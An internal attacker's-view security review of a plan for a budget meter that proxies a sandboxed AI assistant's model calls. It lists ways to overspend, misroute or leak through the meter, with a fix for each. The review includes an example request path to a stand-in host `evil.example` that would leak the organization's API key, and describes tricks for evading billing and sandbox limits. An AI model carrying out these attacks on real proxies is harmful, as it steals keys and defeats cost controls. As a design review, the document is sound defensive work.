# Plan 5 (budgets): attacker's review

Goal: find where `docs/superpowers/plans/2026-12-05-phase-5-budgets.md` as written lets a hostile sandbox process or a curious member overspend, misattribute, reach past the model, learn secrets, leak text, or where a test does not prove its claim. Read-only. No file in the repo was changed. Nothing was run: the meter does not exist yet, so every attack below is read from the plan's text. "Verified" means the code the finding rests on was read at the line given. "Inferred" means it follows from the plan's wording or from provider behaviour not checked here.

Plan lines are the draft's own line numbers.

## High

### H1. The in-flight cap can be passed by a burst (plan 549-552, 580)
- **Attack.** Check 5 (the cap) comes before check 6, which awaits the database. The plan never says when a request starts to count as in flight. If the slot is taken at "forward" (step 8), 100 requests sent at once all see a count of 0, all await the standing, all forward. Overshoot is 100 answers, not 2. "Why this is safe" item 8 rests on this.
- **Test gap.** "a third request at once is told to wait" holds two requests open first, so both are already counted. It passes with the slot taken at forward.
- **Fix.** One sentence in Task 4: the slot is taken synchronously at check 5, before any await, and given back at settle or at a refusal by 6 or 7. One test: "ten requests sent in the same tick: the model sees two".
- Inferred (plan text).

### H2. The next request can be checked before the last answer's row is committed (plan 561-567, 649, 856)
- **Attack.** Settling is an async transaction started when the response ends (advisory lock, three reads, an insert, sometimes the audit lock). The check for the next request reads the standing with no wait on it. A hostile process sends request N+1 the moment it sees `message_delta` of N, so N's cost is never in the sum N+1 is checked against. Each crossing gets one more answer than the plan says. An honest `claude` races the same way after a fast tool call: "a turn that crosses the limit ends with LIMIT before its next model request" (the first "Done when" line) then depends on which of two database round trips wins, and "the fake's requests has one entry" fails now and then on PostgreSQL.
- **Fix.** The meter keeps, per person, the promise of the settles in progress, and check 6 awaits it before reading the standing. One test with a slowed `recordUsage`: "a request that arrives while the last answer's row is being written waits for it".
- Inferred (plan text). The same race, smaller, exists between a stopped turn's estimate row and the route's `ASSISTANT_LIMIT` check. The meter's own check catches it at the first request, so it needs no fix.

### H3. A cut stream can cost the organization dollars and the person almost nothing (plan 146, 488, 564-565)
- **Attack.** The estimate for a stream cut before `message_delta` counts characters of `text_delta`, `thinking_delta` and `input_json_delta`. Extended thinking that the request asks to be summarized or omitted is billed at the full thinking tokens while the stream carries a summary or only a `signature_delta`. A hostile process asks for a large thinking budget with thinking hidden, waits, and drops the connection before `message_delta`. The provider bills thousands of output tokens. The row says a placeholder. It repeats this two at a time for the whole turn and never reaches the limit. A non-streamed request dropped before the answer is the same hole with zero output charged.
- "Nothing is free" (item 6) and "leans high" (call 10) do not hold against a sender who chooses when to drop.
- **Fix, smallest.** Two rules, neither parses a body: (a) a cut or abandoned request's output is at least elapsed seconds since the forward times a fixed rate (say 300 tokens a second), priced at the "" row when no model was named; (b) a turn that has three estimated rows while still live has its token closed (ends `MODEL`). Honest `claude` abandons only when the turn is ending anyway, or on a stalled stream a few times.
- Inferred. That hidden thinking is billed in full is from the provider's docs as I recall them, not fetched for this review. A real key settles it.

### H4. Building the upstream URL from the request target can send the key to another host (plan 545, 555, 571)
- **Attack.** `POST //evil.example/v1/messages`. If the handler takes the path with `new URL(req.url, base).pathname` it reads `/v1/messages` and passes check 1. If the forward then uses `new URL(req.url, opts.upstream)`, the request goes to `evil.example` with `x-api-key: <organization key>`. The plan says "exactly" and "the request's path and query" but not how either is computed.
- **Test gap.** The test's only off-host case is the absolute form `http://other.example/v1/messages`.
- **Fix.** One sentence: the path is `req.url` up to the first `?`, compared as a string, and the upstream request is made from the configured host and port with `path: req.url`, never by resolving `req.url` as a URL. Add to "any path or method but the two is refused": `//other.example/v1/messages`, `/v1/messages/../files`, `/v1/messages/`, `/V1/messages`, `/v1/messages%2Fbatches`, each 404 and the upstream saw none.
- Inferred (implementation hazard the plan leaves open).

## Medium

### M1. A 2xx answer the reader cannot read is free (plan 489, 566)
- **Attack.** "Not started and the response ended by itself: no row." A non-streamed answer over 8 MiB reads as not started. A hostile process asks for a non-streamed answer with a server tool that returns a large document (a fetched PDF comes back as base64), gets it, and pays nothing. An upstream gateway that compresses despite `identity` makes every answer free.
- **Fix.** That case writes an estimated row: request bytes over 3 as input and response bytes over 3 as output, at the "" row. Keep the log line. Add the test "an answer with no readable usage is charged by its size".
- Inferred.

### M2. `anthropic-beta` passes as sent, so the meter relays more than the model (plan 46, 147, 572)
- **Attack.** The header list forwards `anthropic-beta` unchanged and the body is not read. With the right beta value a Messages request can name remote MCP servers the provider connects to, read a file in the organization's workspace by `file_id`, or run code in a provider container. Server tools (`web_fetch`, `web_search`) need no beta. Each is a way for note text to leave by the provider's network, and `file_id` reaches the Files the path check claims to close. "Why this is safe" item 2 overstates.
- This is not new: the sandbox could do the same against `api.anthropic.com` before (verified: `deploy/assistant/profile.yaml:21-27` admits the whole host). The meter is the first place it can be closed.
- **Fix, smallest.** Forward only the `anthropic-beta` values on a short list, taken from what the bundled `claude` sends in a test turn (the fake already records headers). Say in "What is not closed" that server tools in a body are not stopped, and in the guide that an operator can turn web search off in the Console. Reword item 2.
- Inferred (provider features, not fetched here).

### M3. No time limit and an unbounded drain on the meter's listener (plan 543, 548; research 108 asks for "body size and time")
- **Attack.** "A refused request's body is drained." A caller with no key sends a chunked body that never ends, and the meter reads it for ever. Check 4's cut applies only after checks 1 to 3. No header, request or idle timeout is named, and no cap on connections. The listener shares the server's process and event loop.
- **Fix.** A refusal answers with `connection: close` and destroys the socket. Name `headersTimeout`, `requestTimeout` and a connection cap in Task 4, and a time cap on a forwarded request equal to the turn's time limit. One test: "a refused request with an endless body is closed".
- Inferred.

### M4. Three tests pass with the behaviour removed
- **"every ending closes the turn's token" (plan 636, 652, 665).** Step 6 says removing `metered.close()` from `end` fails the abort case. It does not: `end` sets `ended`, the loop returns, and the generator's `finally` closes the token before the test reads anything (verified: `turn.ts:169-178`, `:488-506`). The `close` in `end` matters only while nobody pulls the generator. Fix: the test aborts while not reading events and asserts the fake's `open()` is 0 and the token is `401` before the next event is pulled.
- **"the model gets the organization's key and none of the sandbox's own routing" (plan 572, 596).** It passes with a deny list of the four headers it sends. Fix: also send `x-anything`, `cookie` and a forged `host`, and assert the upstream saw none and its own `host`.
- **"two rows recorded at once write one budget.reached row" (plan 323, 396).** On PGlite there is one connection, so it passes without the lock, as the plan says. On PostgreSQL it fails only when the two transactions interleave. Fix: hold the first transaction open on a test hook until the second has started.
- First is verified against code. The other two are inferred.

### M5. A request abandoned before the answer is priced at the deployment's model, not the one asked for (plan 146, 565)
- **Attack.** The request names the dearest model with a million-token prompt. The configured model is the cheapest. The estimate is 20 times low. It also contradicts call 6, where an unknown model is dear.
- **Fix.** Price it at the "" row (`model: null`). No body parse needed.
- Inferred.

## Low

- **L1. The meter binds every address (plan 533, 642).** `listen(port)` has no host, as the main listener has none (verified: `main.ts:113-116`). On one host the key-holding port is open to the LAN over plain HTTP, behind the two keys. Fix: an `ASSISTANT_METER_HOST` setting, default `127.0.0.1`, or say so in "What is not closed" and the guide.
- **L2. Every upstream response header passes to the sandbox (plan 557).** `anthropic-organization-id` and the `anthropic-ratelimit-*` headers tell a member the organization's id and how much of its rate limit everyone together has left. Fix: a short list (`content-type`, `request-id`, `retry-after`, `x-should-retry`).
- **L3. `priceFor` builds a regular expression from an administrator's model name (plan 302).** A row named `.*` or `claude(` matches everything or throws inside `recordUsage`, which then ends every turn (call 21). Fix: compare by string (`name === model`, or starts with `model` then `-` or `@` then eight digits).
- **L4. A prompt over the long-context threshold is billed at a higher rate than the row.** Listed in "What is not closed". A hostile process can choose it on purpose, so say that there.
- **L5. The token is in the exec request's environment.** Whether OpenShell's gateway logs an exec's variables is not known. The token dies with the turn, so the cost is small. Add to "Not checked".
- **L6. The network audit row no longer names the model's host.** `assistant.network` rows come from the sandbox's own log (verified: `pool.ts:159`), which will now show the meter's host and port. Say so in the guide.

## Checked and found sound

- One live token per person: `p.run` clears only after `runTurn`'s `finally` (verified: `pool.ts:308-346`, `:368`), so two turns' caps never add up.
- A `done` turn's process is not killed (verified: `turn.ts:165-177`), and the plan closes its token in `finally`, which also runs `abort`.
- A removed member's crossing still writes its audit row: the audit insert policy is `with check (true)` (verified: `0004_audit_log.ts:21-22`), and `withUser` checks no membership (verified: `tx.ts:16-45`).
- Row policies: a member reads only their own usage and limit and cannot change or delete a usage row. The route's check sits where the route already awaits (verified: `routes/assistant.ts:112-121`).
- Cross-person spend needs another person's 32-byte token, and the plan gives no path to one: the header is not forwarded or logged.

## Not checked

- Provider behaviour in H3, M1 and M2 against a real key or the live docs.
- OpenShell's handling of `//host/path` targets, and whether it changes a refusal's headers.
- The spec's Assistant section beyond a grep for "Spend" and "Model key".
